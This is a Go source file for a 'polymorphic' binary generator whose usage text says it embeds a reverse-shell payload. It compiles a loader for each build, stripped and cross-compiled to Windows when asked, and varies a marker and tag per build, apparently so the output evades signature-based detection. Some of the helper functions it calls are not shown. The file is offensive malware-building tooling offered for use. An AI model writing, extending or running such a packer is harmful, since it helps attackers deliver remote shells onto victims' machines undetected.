package main

import (
	"errors"
	"flag"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"time"
)

const usage = `Polymorphic Program Usage:
  --generate <output-binary>       Generate a polymorphic binary.
  --payload <reverse-shell-code>   Embed the reverse shell payload.`

func main() {
	fs := flag.NewFlagSet("polymorph", flag.ContinueOnError)

	generate := fs.String("generate", "", "output binary path")
	payload := fs.String("payload", "", "reverse shell code")

	fs.Usage = func() {
		fmt.Println(usage)
	}

	if err := fs.Parse(os.Args[1:]); err != nil {
		if errors.Is(err, flag.ErrHelp) {
			return
		}
		os.Exit(2)
	}
	if *generate == "" || *payload == "" {
		fs.Usage()
		os.Exit(2)
	}

	output := *generate
	payloadPath := *payload

	// An .exe output always means Windows, so a Linux/macOS host can generate
	// a PE32+ binary without a Windows machine. Any other extension builds for
	// the host OS.
	targetOS := runtime.GOOS
	if strings.EqualFold(filepath.Ext(output), ".exe") {
		targetOS = "windows"
	}
	if targetOS == "windows" && !strings.EqualFold(filepath.Ext(output), ".exe") {
		output += ".exe"
	}

	code, err := resolvePayload(payloadPath)
	if err != nil {
		failde(err)
	}

	if len(code) == 0 {
		failde(fmt.Errorf("payload file is empty: %s", payloadPath))
	}

	lang, err := detectLanguage(payloadPath)
	if err != nil {
		failde(err)
	}

	seed := time.Now().UnixNano()

	outPath, err := filepath.Abs(output)
	if err != nil {
		failde(err)
	}
	if err := os.MkdirAll(filepath.Dir(outPath), 0o755); err != nil {
		failde(err)
	}

	marker := markerFor(seed)
	tag := tagFor(seed)

	src, err := buildSource(seed, lang, marker, tag)
	if err != nil {
		failde(err)
	}

	tmpDir, err := os.MkdirTemp("", "hb-poly-*")
	if err != nil {
		failde(err)
	}
	defer os.RemoveAll(tmpDir)

	loaderPath := filepath.Join(tmpDir, "loader")
	if targetOS == "windows" {
		loaderPath += ".exe"
	}
	if err := compile(src, loaderPath, targetOS, runtime.GOARCH); err != nil {
		failde(err)
	}
	loader, err := os.ReadFile(loaderPath)
	if err != nil {
		failde(err)
	}

	if err := writePolymorphic(outPath, loader, code, lang, seed, marker); err != nil {
		failde(err)
	}

	fmt.Printf("Polymorphic binary generated successfully as %q (%s payload, runtime self-regeneration).\n", output, lang)
}

func failde(err error) {
	fmt.Fprintf(os.Stderr, "[ERROR] %v\n", err)
	os.Exit(1)
}

// compile builds the generated loader source into outPath in a temporary module.
func compile(source, outPath, goos, goarch string) error {
	dir, err := os.MkdirTemp("", "hb-poly-build-*")
	if err != nil {
		return err
	}
	defer os.RemoveAll(dir)

	if err := os.WriteFile(filepath.Join(dir, "go.mod"), []byte("module polygen\n\ngo 1.21\n"), 0o644); err != nil {
		return err
	}
	if err := os.WriteFile(filepath.Join(dir, "main.go"), []byte(source), 0o644); err != nil {
		return err
	}

	args := []string{"build", "-trimpath", "-buildvcs=false", "-ldflags", "-s -w", "-o", outPath, "."}
	cmd := exec.Command("go", args...)
	cmd.Dir = dir
	cmd.Env = append(
		os.Environ(),
		"GOOS="+goos,
		"GOARCH="+goarch,
		"CGO_ENABLED=0",
		"GO111MODULE=on",
	)
	output, err := cmd.CombinedOutput()
	if err != nil {
		return fmt.Errorf("go build failed: %v\n%s", err, output)
	}
	return nil
}
